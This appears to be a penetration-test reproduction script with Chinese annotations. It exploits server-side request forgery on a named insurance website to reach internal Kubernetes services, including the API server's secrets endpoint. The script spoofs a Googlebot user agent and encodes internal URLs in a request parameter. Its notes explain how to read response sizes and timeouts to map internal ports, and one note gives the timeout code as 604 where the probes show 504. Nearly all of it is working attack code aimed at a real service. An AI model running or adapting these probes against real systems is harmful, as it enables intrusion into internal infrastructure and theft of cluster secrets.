# 复现（只读，12 发内）
IP=13.226.244.37; H=auto-insurance.money.com; U=24355a10-7c4e-4a51-9d11-24355base001
b64(){ python3 -c "import base64,sys,urllib.parse;print(urllib.parse.quote(base64.b64encode(sys.argv[1].encode()).decode().rstrip('='),safe=''))" "$1"; }
probe(){ curl -sS --noproxy '*' --resolve "$H:443:$IP" -A 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)' \
  "https://$H/kube/decisionhandler/?product=auto&slideTree=default&wizsid=$U&mobile=0&zzq=$(python3 -c 'import secrets;print(secrets.token_hex(4))')&base=$(b64 "$1")" \
  -o /tmp/o.json -w '%{http_code} %{size_download}\n'; python3 -c "import json;d=json.load(open('/tmp/o.json'));r=d['response'];print(r.get('path'),r.get('treeFetchError'),type(r.get('tree')).__name__,str(r.get('tree'))[:120])" 2>/dev/null || head -c 120 /tmp/o.json; }
probe 'http://addressverifier.default.svc.cluster.local:80/?'        # 200/587B tree=dict  ← 阳性对照
probe 'http://127.0.0.1:1/?'                                        # 200/344B tree:null ← 阴性对照
probe 'http://kubernetes.default.svc:8080/%61pi?x='                 # 504/936B 黑洞
probe 'http://kubernetes.default.svc:8080/%76ersion?x='             # 504/936B
probe 'http://kubernetes.default.svc.cluster.local:8080/%76ersion?x=' # 504/936B
probe 'http://decisionhandler.default.svc.cluster.local:8080/?'      # 504/936B ← 证明是端口级而非 kube 特有
probe 'https://kubernetes.default.svc/%76ersion?x='                 # 200/367B treeFetchError:true (TLS)
probe 'https://kubernetes.default.svc/%61pi/v1/namespaces/default/secrets?x=' # 200/393B treeFetchError:true
probe 'https://kubernetes.default.svc:6443/%76ersion?x='             # 504/936B

# 关键点
# 1) base 必须用**标准** base64（字母表无 '_'）+ 全量百分号编码，否则 urlsafe 的 '_' 会让接口 400 {"msg":"Exception Occurred"}（历史坑）。
# 2) 604/936B = CloudFront 网关超时：源站 fetch 挂死，等价于「该 host:port 上无监听且被静默丢弃」，不是「不可达被拒」也不是 kube 语义；连续挂死会偶发 1 次 95B istio-envoy 503（upstream connect error, connection termination），服务本身不受影响。
# 3) treeFetchError:true 且响应 200/短体 = 进入 fetch 后失败（TLS 校验/非 JSON/非 2xx 三者不可分，通道不暴露上游状态码）。